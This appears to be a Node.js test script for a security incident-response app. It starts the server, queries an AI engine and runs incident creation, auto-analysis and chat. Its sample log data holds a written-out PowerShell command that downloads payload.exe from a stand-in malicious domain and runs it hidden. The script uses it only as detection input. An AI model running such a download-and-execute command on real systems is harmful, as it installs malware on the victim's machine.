// Start server, then run full pipeline diagnostics with the fixed .env
import { spawn } from 'child_process';

const server = spawn('npx', ['tsx', 'server.ts'], {
  cwd: process.cwd(),
  shell: true,
  stdio: ['ignore', 'pipe', 'pipe'],
});

let serverLog = '';
server.stdout.on('data', (d) => { serverLog += d.toString(); });
server.stderr.on('data', (d) => { serverLog += d.toString(); });

const BASE = 'http://localhost:3000';
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

async function waitForServer() {
  for (let i = 0; i < 30; i++) {
    try {
      const r = await fetch(`${BASE}/api/health`);
      if (r.ok) return true;
    } catch (e) { /* not up yet */ }
    await sleep(1000);
  }
  return false;
}

async function test(name, fn) {
  try {
    const result = await fn();
    console.log(`✅ ${name}: ${result}`);
  } catch (err) {
    console.log(`❌ ${name}: ${err.message}`);
    if (err.responseData) console.log('   Response:', JSON.stringify(err.responseData).slice(0, 400));
  }
}

const up = await waitForServer();
if (!up) {
  console.log('Server failed to start. Log:');
  console.log(serverLog.slice(-2000));
  process.exit(1);
}
console.log('Server is UP with new GROK key');

// Test AI engine directly
await test('direct AI query (Groq)', async () => {
  const { queryAIEngine } = await import('./backend/ai_engine.ts');
  const text = await queryAIEngine('Say "GROK_IS_WORKING"', 'You are a test bot.', false);
  return text.slice(0, 120);
});

// Create incident
const rawLogs = `2026-07-19T08:30:12Z Sysmon EventID=1 (ProcessCreate) Image="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe" CommandLine="powershell.exe -ExecutionPolicy Bypass -NoProfile -WindowStyle Hidden -Command (New-Object System.Net.WebClient).DownloadFile('http://malicious-domain.com/payload.exe', 'C:\\Users\\Public\\payload.exe'); Start-Process 'C:\\Users\\Public\\payload.exe'"
2026-07-19T08:30:45Z Sysmon EventID=11 (FileCreate) TargetFilename="C:\\Users\\Public\\payload.exe" CreationTime="2026-07-19T08:30:45Z"
2026-07-19T08:31:05Z Security EventID=4625 TargetUserName="administrator" WorkstationName="DC-01" SubStatus="0xC000006A" ipAddress="185.220.101.5"`;

let incidentId = null;
await test('create incident', async () => {
  const r = await fetch(`${BASE}/api/incidents`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ title: 'Verify AI Fix', rawLogs, autoMode: true })
  });
  const d = await r.json();
  if (!r.ok) throw new Error(d.error || `Status ${r.status}`);
  incidentId = d.id;
  return `id=${d.id} riskScore=${d.riskScore} iocs=${d.iocs.length}`;
});

// Run auto-execute pipeline
await test('auto-execute pipeline', async () => {
  const r = await fetch(`${BASE}/api/incidents/${incidentId}/auto-execute`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' }
  });
  const d = await r.json();
  if (!r.ok) throw new Error(d.error || `Status ${r.status}`);
  return `status=${d.status} riskScore=${d.riskScore} attackStory=${d.attackStory?.length} predictions=${d.predictions?.length} detectionRules=${d.detectionRules?.length} mitre=${d.mitreMappings?.length} triage=${d.triageDetails?.severity}`;
});

// Chat
await test('chat', async () => {
  const r = await fetch(`${BASE}/api/incidents/${incidentId}/chat`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ message: 'Summarize this incident' })
  });
  const d = await r.json();
  if (!r.ok) throw new Error(d.error || `Status ${r.status}`);
  const last = d.history?.[d.history.length - 1]?.content || '';
  return `last msg (${last.length} chars): ${last.slice(0, 100)}`;
});

console.log('\n--- Server log tail ---');
console.log(serverLog.slice(-2500));

// Shutdown server
server.kill();
process.exit(0);

